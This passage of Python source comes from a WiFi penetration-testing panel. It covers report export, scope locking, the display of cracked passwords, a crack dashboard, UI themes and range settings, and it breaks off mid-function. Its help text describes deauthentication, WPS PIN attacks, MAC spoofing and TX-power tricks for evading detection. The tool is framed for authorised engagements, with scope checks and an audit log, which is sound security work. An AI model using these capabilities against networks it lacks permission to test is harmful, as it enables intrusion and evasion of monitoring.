        dev = _devstr(a.get("bssid", ""))
        txt.append(f"  {a.get('essid', '?'):<28} {a.get('bssid', '?')}  "
                   f"{fmt_channel(a):>6}  {a.get('privacy', '?'):<10} "
                   f"{a.get('power', '?'):>4}dBm  "
                   f"{counts.get(a.get('bssid', '').upper(), 0)} client(s)"
                   + (f"  [{dev}]" if dev else ""))
    if not aps:
        txt.append("  (no scan data in this session)")
    txt += ["", "-- Capture files --"]
    txt += [f"  {os.path.basename(c)}  ({os.path.getsize(c) // 1024} KB)"
            for c in caps] or ["  (none)"]

    # RF-transmission audit — the chain-of-custody record of every on-air action,
    # and (loudly) anything that landed outside the configured scope. This is the
    # artifact that proves the engagement stayed inside the ROE.
    rf = load_rf_audit(state["workdir"])
    rf_oos = [r for r in rf if r.get("in_scope") is False]
    txt += ["", "-- RF transmissions (chain of custody) --"]
    if rf:
        for r in rf:
            flag = ("" if r.get("in_scope") is None
                    else "  [in-scope]" if r.get("in_scope")
                    else "  [OUT-OF-SCOPE]")
            txt.append(f"  {r.get('ts', ''):<20} {r.get('action', ''):<16} "
                       f"{r.get('bssid') or '-':<17} "
                       f"ch{r.get('channel') or '-'}{flag}"
                       + (f"  {r.get('detail')}" if r.get("detail") else ""))
        if rf_oos:
            txt.append(f"  ** {len(rf_oos)} transmission(s) recorded OUT OF "
                       f"SCOPE — review before delivery **")
    else:
        txt.append("  (no on-air actions logged this engagement)")

    # Crack effort: real per-capture pipeline progress (stages exhausted so far),
    # not a vulnerability claim — shows work invested even on targets not yet
    # cracked (or correctly marked unrecoverable after every stage ran dry).
    progress = _crack_progress_summary(state)
    txt += ["", "-- Crack effort (pipeline stages exhausted per capture) --"]
    if progress:
        for name, n, when in progress:
            txt.append(f"  {name:<28} {n} stage(s) tried, no crack  (as of {when})")
    else:
        txt.append("  (no pipeline runs recorded this engagement)")

    try:
        with open(base + ".txt", "w", encoding="utf-8") as fh:
            fh.write("\n".join(txt) + "\n")
        with open(base + "_networks.csv", "w", encoding="utf-8") as fh:
            fh.write("essid,bssid,channel,privacy,power_dbm,clients,"
                     "device,in_scope\n")
            for a in aps:
                fh.write(",".join(_csv_cell(x) for x in [
                    a.get("essid", ""), a.get("bssid", ""),
                    a.get("channel", ""), a.get("privacy", ""),
                    a.get("power", ""),
                    counts.get(a.get("bssid", "").upper(), 0),
                    _devstr(a.get("bssid", "")),
                    "yes" if in_scope(state, a) else "no",
                ]) + "\n")
        if keys:
            with open(base + "_keys.csv", "w", encoding="utf-8") as fh:
                fh.write("essid,password\n")
                for e, p in keys:
                    fh.write(_csv_cell(e) + "," + _csv_cell(p) + "\n")
        if rf:
            with open(base + "_rf_actions.csv", "w", encoding="utf-8") as fh:
                fh.write("timestamp,action,bssid,channel,in_scope,detail\n")
                for r in rf:
                    insc = ("" if r.get("in_scope") is None
                            else "yes" if r.get("in_scope") else "no")
                    fh.write(",".join(_csv_cell(x) for x in [
                        r.get("ts", ""), r.get("action", ""), r.get("bssid", ""),
                        r.get("channel", ""), insc, r.get("detail", "")]) + "\n")
        if progress:
            with open(base + "_crack_effort.csv", "w", encoding="utf-8") as fh:
                fh.write("capture,stages_exhausted,as_of\n")
                for name, n, when in progress:
                    fh.write(",".join(_csv_cell(x) for x in [name, n, when]) + "\n")
        # Clean HTML deliverable — the version you actually hand someone.
        write_html_report(
            base + ".html",
            {"title": "WiFi Engagement Report", "operator": _operator(),
             "date": f"{ts:%Y-%m-%d %H:%M:%S}", "iface": state.get("iface", "?"),
             "scope": ", ".join(state.get("scope") or [])},
            keys,
            [{"essid": a.get("essid", ""), "bssid": a.get("bssid", ""),
              "channel": a.get("channel", ""),
              "security": classify_security(a)["label"],
              "clients": counts.get(a.get("bssid", "").upper(), 0),
              "device": _devstr(a.get("bssid", "")),
              "in_scope": in_scope(state, a)} for a in aps],
            [(os.path.basename(c), os.path.getsize(c) // 1024) for c in caps],
            rf_actions=rf, crack_progress=progress)
        user = os.environ.get("SUDO_USER")
        if user and shutil.which("chown"):
            for ext in (".txt", "_networks.csv", "_keys.csv",
                        "_rf_actions.csv", "_crack_effort.csv", ".html"):
                if os.path.exists(base + ext):
                    run(["chown", f"{user}:{user}", base + ext])
    except OSError as e:
        err(f"could not write report: {e}")
        ask("press Enter to return to the panel", default="")
        return

    ok(f"report saved → {BOLD}{base}.html{RESET} {GHOST}(hand-to-client){RESET}")
    info(f"text report  → {base}.txt")
    info(f"networks CSV → {base}_networks.csv")
    if keys:
        info(f"keys CSV     → {base}_keys.csv")
    print(f"\n  {GHOST}{len(aps)} networks · {len(caps)} captures · "
          f"{len(keys)} keys recovered{RESET}")
    ask("press Enter to return to the panel", default="")


def _parse_index_list(s, n):
    """Parse '1,3,5' and ranges '1-4' into a sorted list of valid 1..n indices."""
    out = set()
    for part in re.split(r"[,\s]+", (s or "").strip()):
        if not part:
            continue
        mr = re.match(r"^(\d+)-(\d+)$", part)
        if mr:
            a, b = int(mr.group(1)), int(mr.group(2))
            for i in range(min(a, b), max(a, b) + 1):
                if 1 <= i <= n:
                    out.add(i)
        elif part.isdigit() and 1 <= int(part) <= n:
            out.add(int(part))
    return sorted(out)


def _scope_add(state, entries):
    """Append scope entries, de-duplicated case-insensitively. Returns # added."""
    cur = state.get("scope") or []
    have = {c.strip().lower() for c in cur}
    added = 0
    for e in entries:
        e = (e or "").strip()
        if e and e.lower() not in have:
            cur.append(e)
            have.add(e.lower())
            added += 1
    state["scope"] = cur
    if added:
        ok(f"added {added} to scope ({len(cur)} total)")
    else:
        info("nothing new to add")
    return added


def _scope_pick_from_scan(state):
    """Multi-select from the live scan to build scope. Returns entries to add —
    either each AP's exact BSSID, or its ESSID (covers band-steered twins)."""
    aps = state.get("aps") or []
    if not aps:
        warn("no scan yet — run a scan (1) first to pick from live APs.")
        return []
    aps = sorted(aps, key=_ap_power, reverse=True)[:40]
    print(f"\n  {NEON_CYAN}{BOLD}pick APs to lock in scope{RESET} "
          f"{GHOST}(scanned · strongest first){RESET}")
    for i, a in enumerate(aps, 1):
        sec = classify_security(a)
        tag6 = f" {NEON_YELLOW}6E{RESET}" if a.get("band") == "6ghz" else ""
        print(f"    {NEON_CYAN}{i:>2}{RESET} {GHOST}{a['bssid']}{RESET}  "
              f"{_sec_color(sec['kind'])}{sec['tag']:<5}{RESET} "
              f"{_dbm(a['power'])}{GHOST}dBm{RESET}  "
              f"{NEON_PINK}{str(a['essid'])[:26]}{RESET}{tag6}")
    sel = ask("numbers to add (e.g. 1,3,5 or 1-4 · blank cancels)", default="")
    idxs = _parse_index_list(sel, len(aps))
    if not idxs:
        info("nothing picked")
        return []
    picked = [aps[i - 1] for i in idxs]
    mode = ask(f"add {len(picked)}: [b]ssid = these exact APs, [e]ssid = all APs "
               f"with that name?", default="b").strip().lower()
    out = []
    for a in picked:
        ess = a.get("essid") or ""
        if mode.startswith("e") and ess and ess != "<hidden>":
            out.append(ess)
        else:
            out.append(a["bssid"])
    return out


def do_scope(state):
    """Lock the panel to the ESSIDs/BSSIDs you choose — pick them straight from
    the live scan or type them. Additive + de-duplicated; enforced in the target
    picker and every attack (in_scope/scope_ok)."""
    while True:
        _clear_screen()
        _top("// SCOPE", f"{GHOST}locked to the targets you choose{RESET}")
        _bot()
        cur = state.get("scope") or []
        print()
        if cur:
            print(f"  {NEON_GREEN}▸ in scope ({len(cur)}):{RESET}")
            for i, s in enumerate(cur, 1):
                kind = "BSSID" if re.match(r"^[0-9a-f:]{6,17}$", s.lower()) \
                    else "ESSID"
                print(f"    {NEON_CYAN}{i:>2}{RESET} {NEON_YELLOW}{s}{RESET} "
                      f"{GHOST}({kind}){RESET}")
        else:
            print(f"  {GHOST}(none set — every target is allowed){RESET}")
        print(f"\n  {GHOST}Out-of-scope attacks warn + ask before proceeding."
              f"{RESET}")
        print(f"  {GHOST}Match is EXACT (case-insensitive); use * ? for a glob "
              f"(e.g. Corp-*), or a BSSID / OUI prefix.{RESET}")
        print(f"\n  {NEON_CYAN}1{RESET} pick from scanned APs    "
              f"{NEON_CYAN}2{RESET} type ESSID / BSSID")
        print(f"  {NEON_CYAN}3{RESET} remove an entry          "
              f"{NEON_CYAN}4{RESET} clear all")
        ch = ask("scope action (Enter = done)", default="").strip()
        if not ch:
            break
        if ch == "1":
            _scope_add(state, _scope_pick_from_scan(state))
        elif ch == "2":
            val = ask("ESSIDs/BSSIDs to add (comma-separated; * ? glob ok)",
                      default="")
            _scope_add(state, val.split(","))
        elif ch == "3":
            if not cur:
                info("scope is already empty")
            else:
                rem = ask("remove which number(s)? (e.g. 2 or 1,3)", default="")
                idxs = set(_parse_index_list(rem, len(cur)))
                if idxs:
                    state["scope"] = [s for i, s in enumerate(cur, 1)
                                      if i not in idxs]
                    ok(f"removed {len(idxs)} — {len(state['scope'])} left")
        elif ch == "4":
            state["scope"] = []
            ok("scope cleared — all targets allowed")
        else:
            warn("pick 1-4, or Enter to finish")
        save_settings(state)
    save_settings(state)


def _suggestion(state):
    """Pick the most useful next action for the current state (key, blurb).

    Adapts to the card: when injection doesn't work, steer toward the paths that
    don't need it (PMKID, passive capture, cracking) instead of doomed attacks.
    """
    caps = list_captures(state["workdir"])
    if caps:
        return ("x", "Smart-crack a capture you've already grabbed")
    if state.get("injection") is False:
        # This card can't inject, so deauth/WPS/PMKID won't complete. The one
        # thing that works — and is max-OPSEC on ANY card — is Silent capture:
        # listen with zero TX for a device to (re)connect, then crack offline.
        return ("z", "Silent capture — zero-TX, any vendor: listen for a device "
                "to reconnect, then crack it offline. The AP never sees you")
    if not state["aps"]:
        return ("a", "run a full Auto-attack — it scans, captures and cracks")
    return ("a", "Auto-attack the strongest target you've found")


def _norm_mac(mac):
    """A MAC reduced to bare lowercase hex (no separators), '' if none. Used to
    compare a scan BSSID (AA:BB:..) against a 22000 hashline's AP MAC (aabb..)."""
    return re.sub(r"[^0-9a-f]", "", (mac or "").lower())


def _parse_potline(line):
    """Pull (essid, password) out of a hashcat 22000 potfile line.

    Handles BOTH 22000 line shapes, because the panel reads this parser against
    two different sources:
      • the full `hashcat --show` / .hc22000 hash form
          WPA*TYPE*HASH*<AP_MAC>*<STA_MAC>*<ESSID_hex>*…   → ESSID is field 5
      • the condensed form hashcat actually writes to its POTFILE
          <digest_hex>*<ESSID_hex>:<password>              → ESSID is field 1
    `do_results` reads the raw potfile (the condensed form), so taking the ESSID
    only from field 5 left every recovered network showing as "?" — and since
    do_results de-dups on (essid, pw), two networks that share a password then
    collapsed into one row. Pick field 5 when the full form is present, else
    field 1 for the potfile form, so the network name is correct either way."""
    hashline, _, pw = line.partition(":")
    parts = hashline.split("*")
    hexfield = None
    if len(parts) > 5:               # full WPA*TYPE*HASH*AP*STA*ESSID*… form
        hexfield = parts[5]
    elif len(parts) >= 2:            # condensed potfile form: digest*ESSIDhex
        hexfield = parts[1]
    essid = "?"
    if hexfield:
        try:
            essid = bytes.fromhex(hexfield).decode("utf-8", "replace") or "?"
        except ValueError:
            essid = "?"
    return essid, pw


def _potline_bssid(line):
    """The AP MAC (BSSID) from a 22000 potfile line as bare lowercase hex, or ''.
    In WPA*TYPE*HASH*<AP-MAC>*<CLIENT-MAC>*<ESSID-hex>*… the AP MAC is field 3 —
    this is what lets recovery be attributed to the RIGHT AP, never by ESSID
    (two APs can share a name; the key belongs to exactly one BSSID)."""
    hashline = line.partition(":")[0]
    parts = hashline.split("*")
    return _norm_mac(parts[3]) if len(parts) > 3 else ""


def _crack_dashboard_rows(state):
    """Per-target crack status from REAL state only: security kind, whether a
    capture exists for it, and the recovered PSK (hashcat potfile, matched by
    BSSID so a key is never mis-attributed). Pure read — attacks nothing."""
    rows = []
    for a in sorted(state.get("aps", []), key=_ap_power, reverse=True):
        if classify_security(a)["kind"] not in ("wpa_psk", "transition"):
            continue
        if not in_scope(state, a):
            continue
        cap = _cap_for_ap(state, a)
        key = _cap_recovered_key(state, cap, a.get("essid"), a.get("bssid")) \
            if cap else None
        rows.append({"essid": (a.get("essid") or a.get("bssid") or "?"),
                     "bssid": a.get("bssid", ""), "cap": bool(cap), "key": key})
    return rows


def do_crack_dashboard(state):
    """LIVE crack dashboard — one screen, every in-scope PSK target with its real
    status (cracked key / captured-not-cracked / needs-capture), refreshing so you
    can watch Auto-pwn, the PMKID farm or a batched crack land keys in real time.
    Pure read of state + potfile; nothing is attacked from here."""
    def render():
        _clear_screen()
        _top("// CRACK DASHBOARD", f"{GHOST}live target status{RESET}")
        _bot()
        rows = _crack_dashboard_rows(state)
        cracked = sum(1 for r in rows if r["key"])
        havecap = sum(1 for r in rows if r["cap"] and not r["key"])
        need = sum(1 for r in rows if not r["cap"])
        print(f"  {GHOST}targets{RESET} {BOLD}{len(rows)}{RESET}   "
              f"{GHOST}·{RESET}  {NEON_GREEN}{cracked} cracked{RESET}   "
              f"{GHOST}·{RESET}  {NEON_YELLOW}{havecap} captured, not cracked{RESET}"
              f"   {GHOST}·{RESET}  {GHOST}{need} need a capture{RESET}\n")
        if not rows:
            warn("no in-scope PSK targets yet — scan/recall first")
        for r in rows[:40]:
            if r["key"]:
                st = f"{NEON_GREEN}★ {r['key']}{RESET}"
            elif r["cap"]:
                st = f"{NEON_YELLOW}captured · not cracked{RESET}"
            else:
                st = f"{GHOST}needs capture{RESET}"
            print(f"    {r['essid'][:22]:<22} {GHOST}{r['bssid']}{RESET}  {st}")
        if len(rows) > 40:
            print(f"    {GHOST}… +{len(rows) - 40} more{RESET}")
    render()
    if not _TTY:
        return
    info("refreshing every 3s — Ctrl-C to return to the panel")
    try:
        while True:
            time.sleep(3)
            render()
            info("refreshing every 3s — Ctrl-C to return to the panel")
    except KeyboardInterrupt:
        pass


def do_results(state):
    """Show the WiFi passwords recovered so far (hashcat potfile + WPS)."""
    seen, rows = set(), []

    # Handshake / PMKID keys come straight from the hashcat potfile — one file
    # read, instead of re-converting every capture + spawning `hashcat --show` per
    # file on each open (that was ~2 subprocesses × every .cap — very slow). Each
    # cracked WPA key is a `<digest>*<ESSID_hex>:password` line in the potfile;
    # _parse_potline pulls the ESSID + password back out of that condensed form.
    pf = _potfile_path()
    if pf and os.path.exists(pf):
        try:
            with open(pf, encoding="utf-8", errors="ignore") as fh:
                for ln in fh:
                    essid, pw = _parse_potline(ln.strip())
                    if pw and (essid, pw) not in seen:
                        seen.add((essid, pw))
                        rows.append((essid, pw, "handshake/PMKID"))
        except OSError:
            pass

    # WPS-recovered keys (no hashcat needed) + any PIN-only recoveries.
    wps_pins = []
    for rec in load_wps_results(state["workdir"]):
        essid = rec.get("essid", "")
        if rec.get("psk"):
            if (essid, rec["psk"]) not in seen:
                seen.add((essid, rec["psk"]))
                rows.append((essid, rec["psk"], "WPS"))
        elif rec.get("pin"):
            wps_pins.append((essid, rec["pin"]))

    # ── engagement dashboard (command-center summary, all from real state) ──
    aps = state.get("aps", [])
    inscope = [a for a in aps if in_scope(state, a)]
    crackable = sum(1 for a in inscope if classify_security(a)["psk_crackable"])
    wps_unlk = sum(1 for a in inscope
                   if a.get("wps_ver") and not a.get("wps_locked"))
    ncaps = len(list_captures(state["workdir"]))
    scoped = len(state.get("scope") or [])
    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}ENGAGEMENT DASHBOARD{RESET}")
    print(f"    {GHOST}scope{RESET} {'%d entr(y/ies)' % scoped if scoped else 'ALL (none set)'}"
          f"   {GHOST}·{RESET}   {GHOST}APs seen{RESET} {BOLD}{len(aps)}{RESET}"
          f" ({len(inscope)} in-scope)   {GHOST}·{RESET}   "
          f"{GHOST}crackable{RESET} {NEON_GREEN}{crackable}{RESET}")
    print(f"    {GHOST}WPS-fast{RESET} {NEON_GREEN}{wps_unlk}{RESET}"
          f"   {GHOST}·{RESET}   {GHOST}captures on disk{RESET} {BOLD}{ncaps}{RESET}"
          f"   {GHOST}·{RESET}   {GHOST}keys recovered{RESET} "
          f"{NEON_GREEN}{BOLD}{len(rows)}{RESET}")

    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}CRACKED KEYS{RESET}")
    if not rows:
        warn("no keys recovered yet — crack a capture (x/7) or run WPS (p)")
    else:
        print(f"    {BOLD}{'NETWORK (ESSID)':<22}  {'PASSWORD':<22}  SOURCE{RESET}")
        for essid, pw, src in rows:
            print(f"    {NEON_PURPLE}{essid:<22}{RESET}  "
                  f"{NEON_GREEN}{BOLD}{pw:<22}{RESET}  {GHOST}{src}{RESET}")
        ok(f"{len(rows)} key(s) recovered")
    if wps_pins:
        print(f"\n  {GHOST}WPS PIN found but no passphrase yet "
              f"(re-run WPS p — it replays the PIN to fetch the key):{RESET}")
        for essid, pin in wps_pins:
            print(f"    {NEON_PURPLE}{essid:<22}{RESET}  PIN {pin}")
    # Honest per-session WPS scoreboard (real attempts/hits this run, by vendor).
    stats = state.get("wps_stats") or {}
    if stats:
        tt = sum(v["tried"] for v in stats.values())
        th = sum(v["hit"] for v in stats.values())
        print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}WPS THIS SESSION{RESET} "
              f"{GHOST}— {th}/{tt} recovered{RESET}")
        for vk in sorted(stats, key=lambda k: stats[k]["hit"], reverse=True):
            v = stats[vk]
            print(f"    {NEON_PURPLE}{vk:<22}{RESET}  "
                  f"{NEON_GREEN}{v['hit']}{RESET}/{v['tried']} hit")
    # One-keypress copy of a recovered password (you just want the key — clean).
    if rows and (shutil.which("wl-copy") or shutil.which("xclip")
                 or shutil.which("xsel")):
        sel = ask(f"copy a password to clipboard? "
                  f"({'#' if len(rows) > 1 else 'Enter=yes'} · n=no)",
                  default="1" if len(rows) == 1 else "")
        if sel.strip() and sel.strip().lower() not in ("n", "no"):
            try:
                idx = int(sel) - 1
            except ValueError:
                idx = 0
            if 0 <= idx < len(rows):
                tool = clipboard_copy(rows[idx][1])
                if tool:
                    ok(f"copied {BOLD}{rows[idx][0]}{RESET}'s password "
                       f"{GHOST}(via {tool}){RESET}")
                else:
                    warn("clipboard tool found but copy failed (running as root "
                         "may not reach your Wayland/X session)")
    if state.get("aps") and ask("\n[d] live crack dashboard, or Enter to return",
                                default="").strip().lower() == "d":
        do_crack_dashboard(state)
        return
    ask("press Enter to return to the panel", default="")


def do_list(state):
    caps = list_captures(state["workdir"])
    if not caps:
        warn("no captures yet")
    else:
        info(f"{len(caps)} capture file(s) in {state['workdir']}:")
        for c in caps:
            size = os.path.getsize(c) // 1024
            print(f"    {os.path.basename(c):<42} {DIM}{size} KB{RESET}")
    ask("press Enter to return to the panel", default="")


def _theme_swatch(n):
    """4-chip colour preview of a theme: accent1 · accent2 · ok · frame."""
    p = THEMES[n]
    return (f"{_rgb(*p[0])}██{_rgb(*p[1])}██{_rgb(*p[3])}██"
            f"{_rgb(*p[2])}██{RESET}")


def _theme_order():
    """Picker order: Recommended first, then each labeled group. Returns
    (ordered_names, header_before) where header_before[name] is the section
    title to print above that name. Every theme appears exactly once."""
    order, header_before = [], {}

    def add(title, names):
        first = True
        for n in names:
            if n in THEMES and n not in order:
                if first:
                    header_before[n] = title
                    first = False
                order.append(n)

    add("★ RECOMMENDED", THEME_RECOMMENDED)
    for title, names in THEME_GROUPS:
        add(title, names)
    return order, header_before


def _set_theme(state):
    order, header_before = _theme_order()

    def cell(idx):
        nm = order[idx]
        cur = f"{NEON_GREEN}◀{RESET}" if nm == state["theme"] else " "
        anim = (f"{NEON_YELLOW}✦{RESET}"
                if nm in ANIMATED_THEMES or nm == "mrrobot" else " ")
        return (f"{cur}{BOLD}{idx + 1:>2}{RESET} {_theme_swatch(nm)} "
                f"{nm:<11}{anim}")

    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}THEME{RESET} "
          f"{GHOST}(swatch = accent·accent·ok·frame · ✦ animated){RESET}")
    i = 0
    while i < len(order):
        if order[i] in header_before:
            print(f"\n   {NEON_PURPLE}{BOLD}{header_before[order[i]]}{RESET}")
        line = "   " + cell(i)
        # pair into a second column only if the next item isn't a new section
        if i + 1 < len(order) and order[i + 1] not in header_before:
            line += "   " + cell(i + 1)
            i += 2
        else:
            i += 1
        print(line)
    pick = ask("theme number (Enter cancels)", default="")
    if pick.isdigit() and 1 <= int(pick) <= len(order):
        state["theme"] = order[int(pick) - 1]
        set_theme(state["theme"])
        save_settings(state)
        ok(f"theme → {BOLD}{state['theme']}{RESET}")
        if (state.get("animate") and _TTY
                and (state["theme"] in THEME_INTROS
                     or state["theme"] == "mrrobot")):
            banner(animate=True)
            ask("press Enter", default="")


def _set_layout(state):
    """Pick a panel LAYOUT — the structural look, independent of color theme."""
    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}PANEL LAYOUT{RESET} "
          f"{GHOST}(shape only — colors stay on your theme){RESET}")
    for i, n in enumerate(LAYOUT_ORDER, 1):
        blurb = LAYOUTS[n][1]
        cur = f"  {NEON_GREEN}◀ current{RESET}" if n == state.get("layout") else ""
        print(f"    {BOLD}{i}{RESET}  {NEON_PURPLE}{n:<9}{RESET} "
              f"{GHOST}{blurb}{RESET}{cur}")
    print(f"    {GHOST}tip: press {BOLD}l{GHOST} on the panel to cycle layouts "
          f"on the fly (and {BOLD}t{GHOST} to cycle themes).{RESET}")
    pick = ask("layout number (Enter cancels)", default="")
    if pick.isdigit() and 1 <= int(pick) <= len(LAYOUT_ORDER):
        state["layout"] = LAYOUT_ORDER[int(pick) - 1]
        save_settings(state)
        ok(f"panel layout → {BOLD}{state['layout']}{RESET}")


def _cycle_theme(state):
    """On-the-fly: advance to the next theme, apply + persist instantly. The
    panel redraws in the new colours; a one-shot toast names it."""
    order, _ = _theme_order()
    cur = state.get("theme")
    i = (order.index(cur) + 1) % len(order) if cur in order else 0
    state["theme"] = order[i]
    set_theme(state["theme"])
    save_settings(state)
    state["_toast"] = f"theme → {state['theme']}"


def _cycle_layout(state):
    """On-the-fly: advance to the next panel layout, persist, toast its name."""
    cur = state.get("layout")
    i = (LAYOUT_ORDER.index(cur) + 1) % len(LAYOUT_ORDER) \
        if cur in LAYOUT_ORDER else 0
    state["layout"] = LAYOUT_ORDER[i]
    save_settings(state)
    state["_toast"] = f"layout → {state['layout']}"


def _set_band(state):
    offline = bool(state.get("offline")) or not state.get("iface")
    phy = iface_phy(state.get("iface"))
    five = phy_has_5ghz(phy)
    six = phy_has_6ghz(phy)
    if offline:
        # No live radio to probe — let the preference be set anyway; the actual
        # 5/6 GHz capability is verified against the card when one is attached.
        info(f"{GHOST}no radio attached — setting a preference; the card's real "
             f"5/6 GHz support is checked when you go live.{RESET}")
    else:
        info(f"5 GHz on this card: "
             f"{(GREEN + 'yes') if five else (RED + 'no (2.4 GHz only)')}{RESET}")
        info(f"6 GHz (Wi-Fi 6E) on this card: "
             f"{(GREEN + 'yes') if six else (GHOST + 'no')}{RESET}")
    bands = {"1": ("bg", "2.4 GHz"), "2": ("a", "5 GHz"),
             "3": ("abg", "2.4+5 GHz")}
    row = (f"    {BOLD}1{RESET} 2.4 GHz   {BOLD}2{RESET} 5 GHz   "
           f"{BOLD}3{RESET} 2.4+5 GHz")
    if six or offline:
        # 6 GHz needs the -C frequency path (no airodump band letter) — offered
        # when the radio reports 6 GHz, or offline (can't verify, so allow it).
        bands["4"] = ("6", "6 GHz only")
        row += f"   {BOLD}4{RESET} 6 GHz (6E)"
    print(row)
    if six or offline:
        print(f"    {GHOST}6 GHz = recon/visibility survey (maps 6E APs); "
              f"per-AP capture/deauth on 6 GHz isn't wired yet.{RESET}")
    pick = ask("scan band", default="1")
    if pick in bands:
        token = bands[pick][0]
        if not offline and token in ("a", "abg") and not five:
            warn("this card has no 5 GHz radio — keeping 2.4 GHz")
        elif not offline and token == "6" and not six:
            warn("this card has no 6 GHz radio — keeping current band")
        else:
            state["band"] = token
            save_settings(state)
            ok(f"scan band set to {bands[pick][1]}")


def _set_range_profile(state):
    """One-knob distance picker — sets every reach lever from a single choice."""
    _clear_screen()
    _top()
    _row(f"{NEON_PINK}{BOLD}◎ RANGE PROFILE{RESET}",
         f"{GHOST}how far are you reaching?{RESET}")
    _sep()
    live = current_range_profile(state)
    for i, name in enumerate(RANGE_ORDER, 1):
        mark = f"{NEON_GREEN}  ◄ current{RESET}" if live == name else ""
        _row(f"{NEON_CYAN}{i}{RESET} {RANGE_PROFILES[name]['label']}{mark}")
    _sep()
    _row(f"{GHOST}each preset sets: TX boost · sweep passes · per-channel "
         f"dwell · scan time · active probe{RESET}")
    _row(f"{GHOST}EXTREME adds the last two real levers: power-save off (RX) + "
         f"slow legacy rates (farther frames) — slowest, still within the law.{RESET}")
    if live == "custom":
        _row(f"{NEON_PURPLE}currently: custom (hand-tuned){RESET}")
    _bot()
    n = len(RANGE_ORDER)
    _ar = f"{NEON_GREEN}ON{RESET}" if state.get("auto_range") else f"{GHOST}off{RESET}"
    _row(f"{NEON_CYAN}a{RESET} auto-range: {_ar} {GHOST}(let LANCUT pick the "
         f"profile from what's on air each scan){RESET}")
    pick = ask(f"pick 1-{n}, 'a' = toggle auto-range (blank = keep)",
               default="").strip().lower()
    if pick == "a":
        state["auto_range"] = not state.get("auto_range")
        save_settings(state)
        ok(f"auto-range {'ENABLED' if state['auto_range'] else 'disabled'}")
        ask("press Enter", default="")
        return
    if pick.isdigit() and 1 <= int(pick) <= n:
        name = RANGE_ORDER[int(pick) - 1]
        prof = RANGE_PROFILES[name]
        label = apply_range_profile(state, name)
        ok(f"range → {label}")
        if prof["range_boost"]:
            info("TX boost enabled — the next scan runs it and shows the REAL "
                 "dBm your card actually reaches (the driver may clamp it). "
                 "LOUDER = more reach but a bigger, more detectable signature.")
        if prof.get("low_rate"):
            info("EXTREME: power-save off + TX locked to slow legacy rates for "
                 "the farthest-reaching frames. Slower throughput is the trade — "
                 "and this still cannot exceed your regdomain/hardware TX ceiling.")
        if prof["active"]:
            warn("This profile ACTIVELY probes (and deauths) — it transmits and "
                 "is visible on air. Not silent — you can be detected.")
        else:
            info("Passive profile — receive-only listening, transmits nothing "
                 "(best OPSEC).")
        ask("press Enter", default="")


# ─── per-setting detail (so you know EXACTLY what each knob does) ─────────────
# key → (group, one-line precise description). Shown inline when descriptions are
# toggled on (key '.'), and always honest about on-air / OPSEC side effects.
SETTINGS_HELP = {
    "r": ("range", "One preset that sets sweep passes, dwell, scan time, TX boost "
                   "and band together — pick reach vs. stealth in one move."),
    "d": ("range", "Sets your regulatory country code (iw reg set) to unlock the "
                   "channels/power that country permits. Blank = driver default."),
    "m": ("range", "Raises TX power toward the driver/region maximum — longer "
                   "reach, but LOUDER and more detectable. Applied on next scan."),
    "p": ("range", "How many times each scan re-sweeps the band; more passes catch "
                   "weak or intermittent APs at the cost of time."),
    "4": ("range", "Seconds each network scan runs before it stops."),
    "5": ("range", "Seconds airodump dwells on each channel before hopping — "
                   "longer dwell = more frames per channel, slower full sweep."),
    "6": ("range", "Scan also sends probe requests to pull in distant/hidden APs. "
                   "Faster discovery, but no longer passive (noisy on air)."),
    "7": ("attack", "Max seconds to wait for a handshake capture before giving up."),
    "8": ("attack", "How many 802.11 deauth frames to send per round when forcing "
                    "a client to reconnect."),
    "l": ("attack", "Seconds to pause between WPS PIN attempts; higher = less risk "
                    "of tripping a router WPS lockout, 0 = fastest."),
    "1": ("look", "Color palette for the whole panel."),
    "v": ("look", "Overall screen shape/layout (classic HUD vs. frameless styles)."),
    "w": ("look", "Column width for the frameless layouts (classic HUD is fixed)."),
    "y": ("look", "Comfortable vs. compact — compact only drops blank spacer "
                  "lines, never any data."),
    "t": ("look", "Show or hide the live top-targets block on the panel."),
    "o": ("look", "Show or hide the MAC/OPSEC status row — but it is FORCED back "
                  "on whenever your real MAC is actually exposed."),
    "2": ("look", "Which bands scans cover: 2.4, 5, 6 GHz or combinations."),
    "3": ("look", "The intro/boot animation when the panel launches."),
    "9": ("look", "Directory where captures, reports and logs are written."),
    "k": ("opsec", "Spoof a fresh MAC when entering monitor mode so your real "
                   "hardware address never goes on air. Takes effect next launch."),
    "e": ("opsec", "Spoof style: a real vendor OUI (blends in — a WIDS can't flag "
                   "it as random) vs. an honest locally-administered 02: address."),
    "f": ("opsec", "Roll a new spoofed MAC on every scan (per-scan) so activity "
                   "can't be tied to one identity, or keep one MAC (off)."),
    "g": ("opsec", "Randomize the timing between actions so your behaviour is "
                   "harder to fingerprint/script. Transmits nothing itself."),
    "i": ("opsec", "Clamp TX power LOW for a quieter, shorter-range footprint on "
                   "the next monitor session — overrides Max-range boost."),
    "a": ("nav", "How you drive the panel: hybrid (arrow keys + mouse + hotkeys) "
                 "or classic (type a key and Enter)."),
    "h": ("nav", "Click a menu row to run it (hybrid navigation only)."),
    "x": ("nav", "Arrow keys / scroll wheel move the highlight (hybrid only)."),
    "0": ("reset", "Restore every setting to its shipped default."),
    "b": ("reset", "Save all settings to your config and return to the panel."),
}


def _manage_test_vault(state):
    """Add / generate / list / clear the LAB test-vault — passphrases you set on
    your OWN test networks, which the cracker then tries first and recovers
    instantly. Honest: this is a lab aid for networks you control, never a way to
    crack an unknown random key."""
    import secrets
    import string
    while True:
        _clear_screen()
        _top()
        _row(f"{NEON_PINK}{BOLD}⚙ LAB TEST-VAULT{RESET}",
             f"{GHOST}your test PSKs — tried FIRST{RESET}")
        _sep()
        psks = _test_vault_psks(state)
        if psks:
            for p in psks[:20]:
                _row(f"  {NEON_GREEN}•{RESET} {p}")
            if len(psks) > 20:
                _row(f"  {GHOST}… +{len(psks) - 20} more{RESET}")
        else:
            _row(f"{GHOST}(empty — add or generate a test PSK){RESET}")
        _sep()
        _row(f"{GHOST}For networks you CONTROL: record/generate the PSK you set on "
             f"the test AP; the cracker recovers it instantly. Not a crack of "
             f"unknown keys — a real random PSK you didn't record stays "
             f"uncrackable.{RESET}")
        _row(f"{NEON_CYAN}1{RESET} Add a PSK   {NEON_CYAN}2{RESET} Generate random "
